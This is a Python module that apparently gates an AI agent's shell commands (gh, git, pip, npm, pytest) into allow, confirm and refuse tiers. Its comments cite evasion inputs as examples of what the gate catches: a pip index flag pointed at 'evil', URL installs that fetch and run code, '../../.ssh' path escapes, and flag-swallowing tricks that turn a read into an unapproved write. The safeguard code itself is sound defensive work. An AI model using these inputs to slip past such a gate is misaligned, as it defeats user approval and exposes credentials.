        )
    value_taking = _value_taking_flags(rule)
    for letter in token[1:]:
        if letter == "=":
            break
        flag = f"-{letter}"
        if flag in denied:
            return flag
        if flag in value_taking:
            break
    return None


def _denied_flag_message(
    policy: BinaryPolicy, prefix: str, token: str, name: str, denied: str, reason: str
) -> str:
    """The refusal for a denied flag, naming the flag the CLI reads *token* as."""
    if denied == name:
        return f"'{policy.binary} {prefix}{denied}' is not allowed: {reason}."
    return (
        f"'{policy.binary} {prefix}{token}' is not allowed "
        f"({policy.binary} reads it as {denied}): {reason}."
    )


def _empty_value(spelled: str, name: str, *, attached_only: bool = False) -> str:
    example = f"{name}=<value>" if attached_only else f"{name} <value>"
    return (
        f"'{spelled}' is not allowed: {name} needs a value, and nothing follows "
        f"its '='. Pass the value itself, e.g. '{example}'."
    )


def validate_invocation(policy: BinaryPolicy, argv: Sequence[str]) -> str | None:
    """May this invocation run with **nobody asked**? Returns an error, or None.

    The narrow question, and the one a caller deciding whether to skip the
    confirmation prompt must ask. ``None`` means yes — the ALLOW tier only. A
    write the user *could* approve answers with the CONFIRM message rather than
    ``None``, so a caller that has not been taught about the third tier keeps
    refusing writes instead of running them unasked.

    Use :func:`classify_invocation` where the three tiers are actually
    distinguished (a host that can raise a prompt).

    *argv* is the shlex-split command, ``argv[0]`` being the binary.
    """
    decision = classify_invocation(policy, argv)
    return None if decision.allowed else decision.message


def _refuse(message: str) -> InvocationDecision:
    return InvocationDecision(REFUSE, message)


def _never_offered(
    policy: BinaryPolicy, subcommand: str, rule: Subcommand, rest: Sequence[str]
) -> InvocationDecision | None:
    """The refusal for an action no approval may run, else None.

    Checked before any flag or shape refusal, since those may be offered once.
    With a flag in front the action is unknowable, so every bare word is read
    as it: an over-read that only refuses a line already refused.
    """
    if not rest:
        return None
    candidates = (
        [token for token in rest if not token.startswith("-")]
        if rest[0].startswith("-")
        else [rest[0]]
    )
    action = next(
        (word for word in candidates if word.lower() in rule.never_offered_actions),
        None,
    )
    if action is None:
        return None
    reason = rule.never_offered_actions[action.lower()]
    return InvocationDecision(
        REFUSE,
        f"'{policy.binary} {subcommand} {action.lower()}' is not permitted for "
        f"GAIA: {reason}.",
        never_offered=True,
    )


def _escaping_value(policy: BinaryPolicy, name: str, value: str | None) -> str:
    """The refusal for a path-valued flag aimed outside the checkout."""
    spelled = " ".join(filter(None, (name, value)))
    return (
        f"'{policy.binary} {spelled}' is not allowed: {name} names a file this "
        "command writes, and it has to stay inside the project — no leading "
        "'/', drive letter, or '..' component. Use a path relative to the "
        "checkout."
    )


def _known_flags(policy: BinaryPolicy, rule: Subcommand) -> frozenset[str]:
    """Every flag *rule* declares, in any of the four ways it can declare one."""
    return (
        rule.allowed_flags
        | policy.bare_flags
        | rule.inline_value_flags
        | rule.path_value_flags
        | frozenset(rule.flag_values)
        | frozenset(rule.value_flags)
        | frozenset(rule.flag_value_prefixes)
    )


def _is_known_flag(policy: BinaryPolicy, rule: Subcommand, name: str) -> bool:
    return name in _known_flags(policy, rule)


def _confirm(
    policy: BinaryPolicy, rule: Subcommand, spelled: str
) -> InvocationDecision:
    """The CONFIRM verdict for *spelled*, in this rule's own words."""
    return InvocationDecision(
        CONFIRM,
        f"'{spelled}' {rule.confirm_reason or policy.confirm_summary}, so it "
        "runs only after you approve this exact command.",
    )


def _denied_operand(rule: Subcommand, binary: str, token: str | None) -> str | None:
    """The refusal *token* earns as an operand or a flag value, or None.

    Applied to both because the distinction is spelling, not substance: for
    ``pip``, ``install https://x`` and ``install -r https://x`` fetch and run
    the same remote code.
    """
    if not token or (
        not rule.denied_operand_prefixes and not rule.denied_operand_substrings
    ):
        return None
    lowered = token.lower()
    for prefix, reason in rule.denied_operand_prefixes.items():
        # A scheme-carrying prefix is matched anywhere in the token: PEP 508's
        # `pkg @ https://…` puts the package name in front of the URL, and that
        # is the same fetch-and-run as the bare URL.
        anywhere = ":" in prefix or "+" in prefix
        if lowered.startswith(prefix) or (anywhere and prefix in lowered):
            return f"'{binary} … {token}' is not allowed: {reason}."
    for substring, reason in rule.denied_operand_substrings.items():
        if substring in lowered:
            return f"'{binary} … {token}' is not allowed: {reason}."
    return None


def _spelled_gate_flags(
    policy: BinaryPolicy, rule: Subcommand, token: str, name: str
) -> frozenset[str]:
    """The operand-gate flags *token* spells, or empty.

    A gate flag decides whether an operand may appear at all
    (:attr:`Subcommand.operands_require_flags` /
    :attr:`Subcommand.operands_refuse_flags`), so it has to be read the way
    the CLI reads it: a unique long-option abbreviation (``--work`` for
    ``--worktree``) and every letter of a short cluster (``-SW`` is ``-S``
    and ``-W``) count, and a letter that takes a value ends the cluster:
    the rest of the token is its value, not another flag. Without this, the
    gate would read ``git restore -SW file`` as staged-only and allow it,
    while git restores the working tree too.
    """
    gate = rule.operands_require_flags | rule.operands_refuse_flags
    if not gate:
        return frozenset()
    if policy.single_dash_long:
        return frozenset({name}) if name in gate else frozenset()
    if token.startswith("--"):
        if name in gate:
            return frozenset({name})
        if not policy.abbreviated_options:
            return frozenset()
        return frozenset(flag for flag in gate if _long_flag_matches(name, flag))
    value_taking = _value_taking_flags(rule)
    spelled: set[str] = set()
    for letter in token[1:]:
        if letter == "=":
            break
        flag = f"-{letter}"
        if flag in gate:
            spelled.add(flag)
        if flag in value_taking:
            break
    return frozenset(spelled)


def classify_invocation(
    policy: BinaryPolicy, argv: Sequence[str]
) -> InvocationDecision:
    """Sort one granted invocation into ALLOW / CONFIRM / REFUSE.

    *argv* is the shlex-split command, ``argv[0]`` being the binary.

    Deciding, not enforcing: a ``CONFIRM`` verdict is the gate saying the user
    may be *asked*, never that the command has been approved. The approval
    itself lives in ``Agent._execute_tool``.
    """
    tokens = list(argv[1:])

    if policy.positional is not None:
        return _classify_positional_invocation(policy, tokens)

    allowed_subcommands = ", ".join(sorted(policy.subcommands))

    # Leading flags may only be the valueless ones (`gh --version`); anything
    # else before the subcommand could carry a value and shift the parse.
    index = 0
    while index < len(tokens) and tokens[index].startswith("-"):
        if (
            _flag_name(tokens[index], single_dash_long=policy.single_dash_long)
            not in policy.bare_flags
        ):
            return _refuse(
                f"'{policy.binary} {tokens[index]}' is not allowed: only "
                f"{', '.join(sorted(policy.bare_flags))} may precede a subcommand. "
                f"Put the subcommand first, e.g. '{policy.binary} "
                f"{sorted(policy.subcommands)[0]} ...'."
            )
        index += 1

    if index >= len(tokens):
        return _ALLOWED  # bare `gh`, `gh --version` — help text only

    subcommand = tokens[index].lower()
    if policy.binary == "gaia" and subcommand in HUMAN_ONLY_GAIA_SUBCOMMANDS:
        return InvocationDecision(
            REFUSE, human_only_message(f"gaia {subcommand}") + ".", never_offered=True
        )
    rule = policy.subcommands.get(subcommand)
    if rule is None:
        # Only mention the write tier when this policy actually has one — a
        # read-only binary promising "writes ask you first" sends the model
        # hunting for a write that does not exist.
        has_writes = any(r.confirm_actions for r in policy.subcommands.values())
        tiers = "the few writes among them always ask you first. " if has_writes else ""
        return _refuse(
            f"'{policy.binary} {subcommand}' is not allowed. The {policy.binary} "
            f"commands GAIA can run are: {allowed_subcommands} — "
            f"{tiers}{policy.refuse_note}"
        )

    rest = tokens[index + 1 :]

    never = _never_offered(policy, subcommand, rule, rest)
    if never is not None:
        return never

    # The action must be the FIRST token after the subcommand. Not a style rule
    # — it is what keeps GAIA's verdict and cobra's dispatch on the same token.
    #
    # ``gh``'s parser strips a value for any flag it cannot prove is boolean AT
    # THAT LEVEL, including one it has never heard of. So in
    # ``gh label -f list create``, cobra eats ``list`` as ``-f``'s value and
    # dispatches ``create`` — while a scanner that merely skips unknown flags
    # sees ``list`` and calls it a read. That divergence turns a repo write into
    # an unprompted one, and no allowlist of value-flags closes it: the next gh
    # release can add a flag this table has never seen.
    #
    # Refusing a leading flag removes the ambiguity instead of chasing it. It
    # costs nothing real — nobody writes ``gh issue --repo x list`` — and the
    # refusal says how to spell it.
    # Only where there IS an action to swallow. A `confirm`-only rule
    # (`npm ci`) has none: every non-flag token is refused wherever it sits,
    # and no flag of such a rule is declared value-taking, so nothing can be
    # eaten. Applying the rule there would refuse `npm ci --no-audit` with a
    # message about an action that does not exist.
    has_actions = bool(rule.actions or rule.confirm_actions)
    if (
        not rule.free_form
        and has_actions
        and rest
        and rest[0].startswith("-")
        and rest[0] != "-"
    ):
        return _refuse(
            f"'{policy.binary} {subcommand} {rest[0]}' is not allowed: the "
            f"action has to come first. Write '{policy.binary} {subcommand} "
            f"<action> {rest[0]} ...' instead — allowed actions are "
            f"{_spell_actions(rule)}. A flag ahead of the action can swallow it "
            f"and leave a different action in its place, so {policy.binary} "
            "would run something other than what was checked."
        )

    action: str | None = None
    operands: list[str] = []
    seen_flags: set[str] = set()
    has_gate = bool(rule.operands_require_flags or rule.operands_refuse_flags)
    cursor = 0
    while cursor < len(rest):
        token = rest[cursor]
        cursor += 1
        if not token.startswith("-") or token == "-":
            if policy.github_only and (
                _positional_names_another_server(token)
                # gh reads the first part of any x/y/z as a host (localhost/o/r);
                # only `gh api` takes a longer path, and it is always github.com.
                or (subcommand != "api" and token.count("/") > 1)
            ):
                return _refuse(_off_github(policy, subcommand, token))
            denial = _denied_operand(rule, policy.binary, token)
            if denial is not None:
                return _refuse(denial)
            if rule.no_operands:
                return _refuse(
                    f"'{policy.binary} {subcommand} {token}' is not allowed: "
                    f"'{policy.binary} {subcommand}' reads; naming something "
                    "after it makes it a write this grant does not offer."
                )
            operands.append(token)
            if rule.max_operands is not None and len(operands) > rule.max_operands:
                return _refuse(
                    f"'{policy.binary} {subcommand} {token}' is not allowed: "
                    f"'{policy.binary} {subcommand}' takes at most "
                    f"{rule.max_operands} operand"
                    f"{'s' if rule.max_operands != 1 else ''}, and an extra "
                    "one changes what the call does rather than what it acts "
                    "on. Name only the operand this grant covers."
                )
            if action is None:
                action = token
            continue

        name, inline = _split_flag(token, single_dash_long=policy.single_dash_long)
        if has_gate:
            seen_flags |= _spelled_gate_flags(policy, rule, token, name)
        # Checked before the action is classified, so a denied flag refuses the
        # call outright — a confirmable write carrying one never reaches a
        # prompt, because the flag is the escalation, not the write.
        denied = _spelled_denied_flag(policy, rule, token, name)
        if denied is not None:
            reason = rule.denied_flag_reasons.get(
                denied,
                "that flag sends a request body, which makes the call a write",
            )
            return _refuse(
                _denied_flag_message(
                    policy, f"{subcommand} ", token, name, denied, reason
                )
            )
        if (
            policy.refuse_bundled_short_flags
            and not token.startswith("--")
            and len(token) > 2
        ):
            return _refuse(
                f"'{policy.binary} {subcommand} {token}' is not allowed: "
                f"{policy.binary} may read it as several flags. Write each flag "
                f"on its own and its value after a space, like '-L 5'."
            )

        # A flag this rule only ever reviewed as VALUELESS must not arrive
        # carrying a value. `pip install -fhttps://evil/simple` is one token,
        # and dropping its value re-points the index behind a prompt that
        # shows the flag as harmless. The positional path has always refused
        # this shape; the subcommand path has to as well.
        if name in rule.allowed_flags and inline is not None:
            return _refuse(
                f"'{policy.binary} {subcommand} {token}' is not allowed: "
                f"{name} takes no value under this grant, so a value attached "
                "to it would go unchecked. Pass it on its own."
            )

        if name in rule.inline_value_flags:
            if inline is None:
                return _refuse(
                    f"'{policy.binary} {subcommand} {name}' is not allowed "
                    f"spaced: write '{name}=<value>'. Spaced, the value cannot "
                    "be told apart from the operand this subcommand refuses."
                )
            if inline == "":
                return _refuse(
                    _empty_value(
                        f"{policy.binary} {subcommand} {token}",
                        name,
                        attached_only=True,
                    )
                )
            denial = _denied_operand(rule, policy.binary, inline)
            if denial is not None:
                return _refuse(denial)
            continue

        # An allowlist, when the rule asks for one: a flag nobody reviewed is
        # refused rather than passed through to the CLI's own parser.
        # ``strict_flags`` asks outright; a rule that spells out
        # ``allowed_flags`` has asked by listing them.
        if (rule.strict_flags or rule.allowed_flags) and not _is_known_flag(
            policy, rule, name
        ):
            known = ", ".join(sorted(_known_flags(policy, rule)))
            if rule.strict_flags:
                return _refuse(
                    f"'{policy.binary} {subcommand} {name}' is not allowed. This "
                    f"grant reads {policy.binary}'s flags as an allowlist, because "
                    "a flag of this CLI can name a program to run; it covers "
                    f"{known}."
                )
            return _refuse(
                f"'{policy.binary} {subcommand} {name}' is not allowed. This "
                f"grant covers a fixed set of read-only flags: {known}."
            )

        takes_value = (
            name in rule.flag_values
            or name in rule.value_flags
            or name in rule.path_value_flags
        )
        if takes_value and inline == "":
            return _refuse(_empty_value(f"{policy.binary} {subcommand} {token}", name))
        value = inline
        if takes_value and inline is None:
            value = rest[cursor] if cursor < len(rest) else None
            cursor += 1  # the value is never the action positional

        if takes_value and policy.github_only and value is not None:
            if _names_another_server(value) or (
                name in ("-R", "--repo") and not _OWNER_REPO.fullmatch(value)
            ):
                return _refuse(_off_github(policy, subcommand, f"{name} {value}"))

        if takes_value:
            denial = _denied_operand(rule, policy.binary, value)
            if denial is not None:
                return _refuse(denial)
            if name in rule.path_value_flags and (
                value is None or _unsafe_operand(value)
            ):
                return _refuse(_escaping_value(policy, name, value))

        if name in rule.flag_values:
            allowed = rule.flag_values[name]
            if value is None or value.lower() not in allowed:
                spelled = " ".join(filter(None, (name, value)))
                return _refuse(
                    f"'{policy.binary} {subcommand} {spelled}' is not allowed: "
                    f"{name} may only be "
                    f"{', '.join(sorted(v.upper() for v in allowed))}. "
                    "Other methods can modify the remote."
                )

    # The operand gate is judged after the loop, not as each operand is read:
    # a flag that decides whether an operand may appear can follow it
    # (`git restore file --staged`), so the whole invocation has to be read
    # before any operand is judged. A refusal here is still a refusal, never
    # a prompt: the forms it catches discard uncommitted work, and an
    # unattended run would approve a prompt for them without seeing it.
    if operands and (rule.operands_require_flags or rule.operands_refuse_flags):
        spelled = f"{policy.binary} {subcommand} {' '.join(operands)}"
        clashing = sorted(rule.operands_refuse_flags & seen_flags)
        if clashing:
            return _refuse(
                f"'{spelled}' is not allowed: {' '.join(clashing)} makes "
                "this overwrite the working tree, so uncommitted changes to "
                "those files are lost. Run it without that flag, or let the "
                "user run the command."
            )
        if rule.operands_require_flags and not (
            rule.operands_require_flags & seen_flags
        ):
            return _refuse(
                f"'{spelled}' is not allowed: operands need "
                f"{' or '.join(sorted(rule.operands_require_flags))}. "
                "Without it this overwrites files in the working tree, and "
                "uncommitted changes to them are lost."
            )

    if (
        rule.relative_endpoint
        and action is not None
        and ("://" in action or action.startswith("//") or ":" in action.split("/")[0])
    ):
        return _refuse(
            f"'{policy.binary} {subcommand} {action}' is not allowed: name an API "
            f"path such as repos/OWNER/REPO/pulls, not a URL — a URL can send "
            "the request to another server."
        )

    if action is not None and action.lower().strip("/") in rule.denied_actions:
        return _refuse(
            f"'{policy.binary} {subcommand} {action}' is not allowed: it can "
            "mutate the remote even through what looks like a read."
        )

    if rule.free_form:
        # The subcommand carries the whole meaning (`git commit`, `npm run x`);
        # its first positional is data, so there is no action to classify.
        return (
            _confirm(policy, rule, f"{policy.binary} {subcommand}")
            if rule.confirm
            else _ALLOWED
        )

    if action is None:
        # `npm ci` — the bare subcommand IS the invocation, and it is a write.
        if rule.confirm:
            return _confirm(policy, rule, f"{policy.binary} {subcommand}")
        return _refuse(
            f"'{policy.binary} {subcommand}' needs an action: "
            f"{_spell_actions(rule)}."
        )

    if action.lower() in rule.confirm_actions:
        return _confirm(policy, rule, f"{policy.binary} {subcommand} {action.lower()}")

    if action.lower() not in rule.actions:
        if rule.confirm and not rule.actions:
            # `npm install` is the lockfile install this grant offers; the same
            # word plus a package name is a fetch-and-run of someone else's code.
            return _refuse(
                f"'{policy.binary} {subcommand} {action}' is not allowed: this "
                f"grant covers '{policy.binary} {subcommand}' on its own, "
                "acting on what the project already declares. Naming something "
                "on the command line makes it act on that instead, which is a "
                "different call than the one a prompt would describe."
            )
        return _refuse(
            f"'{policy.binary} {subcommand} {action}' is not allowed. "
            f"Allowed {subcommand} actions: {_spell_actions(rule)}."
        )

    return _ALLOWED


def classify_ungranted_invocation(
    policy: BinaryPolicy, argv: Sequence[str]
) -> InvocationDecision:
    """The verdict for a policed binary invoked with **no skill grant at all**.

    Only :attr:`BinaryPolicy.ungranted` subcommands run unasked. Everything
    else answers REFUSE here, and the shell tool decides what that means: a
    call the granted policy would run or confirm goes to the user's prompt
    instead (no grant means no pre-approval, not no), and a call the granted
    policy refuses stays refused.

    Nearly every policy leaves ``ungranted`` empty. It is non-empty only for a
    binary that had a read-only floor in the shell tool's whitelist *before* it
    had a policy — ``git status`` — so that floor keeps working without the
    binary needing a second, looser table beside this one.

    The messages are what a person reads when nobody could be asked, so they
    say what the user can do, not which grant is missing.
    """
    if not policy.ungranted:
        return _refuse(
            f"'{policy.binary}' runs only after you approve the exact command."
        )

    subcommand = next(
        (token.lower() for token in argv[1:] if not token.startswith("-")), ""
    )
    if not subcommand:
        # Bare `git` / `git --version` — help text, and allowed before this
        # binary had a policy. Nothing to gate.
        return classify_invocation(policy, argv)
    if subcommand in policy.ungranted:
        # Inside the floor, the full policy still applies: `git branch` reads,
        # `git branch -D` is a denied flag either way.
        decision = classify_invocation(policy, argv)
        if decision.outcome != CONFIRM:
            return decision

    spelled = f"{policy.binary} {subcommand}".strip()
    return _refuse(
        f"'{spelled}' runs only after you approve the exact command. Unasked, "
        f"GAIA runs only read-only {policy.binary}: "
        f"{', '.join(sorted(policy.ungranted))}."
    )


def _spell_actions(rule: Subcommand) -> str:
    """The subcommand's actions, saying which ones stop to ask.

    One string rather than two lists: a model reading "allowed actions: list,
    view" concludes it cannot comment at all and goes back to drafting, which
    is the dead end this tier exists to remove.
    """
    reads = ", ".join(sorted(rule.actions))
    if not rule.confirm_actions:
        return reads
    writes = ", ".join(sorted(rule.confirm_actions))
    asks = (
        "which asks you to approve it first"
        if len(rule.confirm_actions) == 1
        else "which ask you to approve them first"
    )
    if not reads:
        return f"{writes} ({asks})"
    return f"{reads} — plus {writes}, {asks}"


_UNSAFE_OPERAND_RE = re.compile(r"^[a-zA-Z]:[\\/]")


def _unsafe_operand(token: str) -> bool:
    """True when *token* could name a path outside the project checkout.

    Purely lexical — ``validate_invocation`` is never given a cwd, so it can
    only refuse shapes that are never a legitimate in-repo test path: a POSIX
    absolute path, a Windows drive letter, or a ``..`` path component.

    It is a second line rather than the only one: the shell tool's own
    path-traversal scan skips a granted segment only when the policy declares
    :attr:`BinaryPolicy.remote_operands`, which ``gh`` does and no local CLI
    does. Both checks run for ``pytest``, ``python`` and the formatters.
    """
    if token.startswith(("/", "\\")):
        return True
    if _UNSAFE_OPERAND_RE.match(token):
        return True
    return ".." in re.split(r"[\\/]", token)


def _classify_positional_invocation(
    policy: BinaryPolicy, tokens: Sequence[str]
) -> InvocationDecision:
    """:func:`classify_invocation` for a :attr:`BinaryPolicy.positional` binary.

    No subcommand step: every token is either a path operand or a flag, and
    flags are checked against an ALLOWLIST (``rule.allowed_flags`` /
    ``value_flags`` / ``flag_values`` / ``flag_value_prefixes``), not the
    subcommand path's denylist — see the "Flags are an ALLOWLIST here"
    comment on the ``pytest`` entry for why.

    Two shapes end the scan early, because after them the tokens stop being
    this binary's: :attr:`Subcommand.delegate_flag` (``python -m pytest`` is
    re-classified as ``pytest``) and :attr:`Subcommand.script_args` (after
    ``python util/lint.py``, ``--all`` is lint.py's flag, not python's).
    """
    rule = policy.positional
    known_flags = _known_flags(policy, rule)

    cursor = 0
    while cursor < len(tokens):
        token = tokens[cursor]
        cursor += 1

        if not token.startswith("-") or token == "-":
            denial = _denied_operand(rule, policy.binary, token)
            if denial is not None:
                return _refuse(denial)
            if rule.path_operands and _unsafe_operand(token):
                return _refuse(
                    f"'{policy.binary} {token}' is not allowed: operand paths "
                    "must stay inside the project checkout — no leading '/', "
                    "drive letter, or '..' component."
                )
            if rule.script_args:
                return _classify_script_arguments(policy, token, tokens[cursor:])
            continue

        name, inline = _split_flag(token, single_dash_long=policy.single_dash_long)

        denied = _spelled_denied_flag(policy, rule, token, name)
        if denied is not None:
            reason = rule.denied_flag_reasons.get(
                denied, "it is outside this grant's read-only flag set"
            )
            return _refuse(
                _denied_flag_message(policy, "", token, name, denied, reason)
            )

        if name in rule.allowed_flags or name in policy.bare_flags:
            if inline is not None:
                # A bundled/'='-attached form on a flag we only ever validated
                # as bare (`-xvs`, `--quiet=1`) could smuggle an unreviewed
                # flag or value past this allowlist unexamined.
                return _refuse(
                    f"'{policy.binary} {token}' is not allowed: {name} takes "
                    "no value — pass it on its own, e.g. "
                    f"'{policy.binary} {name} ...' not bundled or '='-attached."
                )
            continue

        takes_value = (
            name in rule.flag_values
            or name in rule.value_flags
            or name in rule.path_value_flags
            or name in rule.flag_value_prefixes
        )
        if not takes_value:
            return _refuse(
                f"'{policy.binary} {name}' is not allowed. This skill's grant "
                f"covers a fixed set of flags: {', '.join(sorted(known_flags))}."
            )

        if inline == "":
            return _refuse(_empty_value(f"{policy.binary} {token}", name))
        value = inline
        if inline is None:
            value = tokens[cursor] if cursor < len(tokens) else None
            cursor += 1  # the value is never mistaken for a path operand

        denial = _denied_operand(rule, policy.binary, value)
        if denial is not None:
            return _refuse(denial)

        if name in rule.path_value_flags and (value is None or _unsafe_operand(value)):
            return _refuse(_escaping_value(policy, name, value))

        if name in rule.flag_values:
            allowed = rule.flag_values[name]
            if value is None or value.lower() not in allowed:
                spelled = " ".join(filter(None, (name, value)))
                return _refuse(
                    f"'{policy.binary} {spelled}' is not allowed: {name} may "
                    f"only be {', '.join(sorted(allowed))}."
                )
            if name == rule.delegate_flag:
                return _delegate(policy, value.lower(), tokens[cursor:])
        elif name in rule.flag_value_prefixes:
            prefixes = rule.flag_value_prefixes[name]
            if value is None or not any(
                value.lower().startswith(prefix) for prefix in prefixes
            ):
                spelled = " ".join(filter(None, (name, value)))
                return _refuse(
                    f"'{policy.binary} {spelled}' is not allowed: {name} only "
                    f"accepts a value starting with "
                    f"{', '.join(sorted(prefixes))!r}."
                )
        # else: a bare `value_flags` entry (e.g. -k, -m, --maxfail) — any
        # value is accepted, matching gh's `value_flags` semantics.

    return _ALLOWED


def _delegate(
    policy: BinaryPolicy, module: str, rest: Sequence[str]
) -> InvocationDecision:
    """Re-classify ``<binary> -m <module> …`` against *module*'s own policy.

    The rule that keeps ``-m`` from being a hole straight through the table:
    ``python -m pytest --pdb`` must be refused for exactly the reason
    ``pytest --pdb`` is. Every value a ``delegate_flag`` accepts therefore has
    to be a policed binary — enforced by the flag's ``flag_values`` allowlist
    plus a table-wide test, so a module added without a policy fails loudly
    here rather than running unchecked.
    """
    target = BINARY_POLICIES.get(module)
    if target is None:
        raise KeyError(
            f"BinaryPolicy({policy.binary!r}) accepts '-m {module}' but "
            f"BINARY_POLICIES has no entry for {module!r}, so the delegated "
            "invocation cannot be gated. Every delegate_flag value must name a "
            "policed binary."
        )
    return classify_invocation(target, [module, *rest])


#: The leading flag of a token, so a path attached to it can be checked too.
#: ``-o../x`` and ``--config=/etc/x`` both carry a path the bare
#: :func:`_unsafe_operand` scan would read as one opaque word.
_ATTACHED_VALUE_RE = re.compile(r"^-+[A-Za-z0-9][A-Za-z0-9-]*[=:]?")


def _operand_escapes(token: str) -> bool:
    """True when *token*, or a path attached to it, points outside the checkout.

    Three shapes carry a path in one token and all three have to be read:
    ``../x`` bare, ``key=../x`` (a script's own option syntax), and ``-o../x``
    (a short flag with its value attached).
    """
    if _unsafe_operand(token):
        return True
    if _unsafe_operand(token.partition("=")[2]):
        return True
    if not token.startswith("-"):
        return False
    attached = _ATTACHED_VALUE_RE.sub("", token, count=1)
    return bool(attached) and _unsafe_operand(attached)


def _classify_script_arguments(
    policy: BinaryPolicy, script: str, rest: Sequence[str]
) -> InvocationDecision:
    """The verdict once a positional binary has been handed a program to run.

    ``python util/lint.py --all --fix`` — ``--all`` is lint.py's flag, and this
    table has no opinion on another program's argument grammar. Nor does it
    need one: running an in-checkout script is the trust boundary the grant
    already crossed. ``execute_python_file`` separately requires confirmation;
    this skill grant pre-authorizes scripts and does not sandbox their effects.

    What still holds is containment: no argument may point outside the
    checkout, so a granted script cannot be aimed at ``../../.ssh``.
    """
    for token in rest:
        if _operand_escapes(token):
            return _refuse(
                f"'{policy.binary} {script} … {token}' is not allowed: an "
                "argument may not point outside the project checkout — no "
                "leading '/', drive letter, or '..' component."
            )
    return _ALLOWED
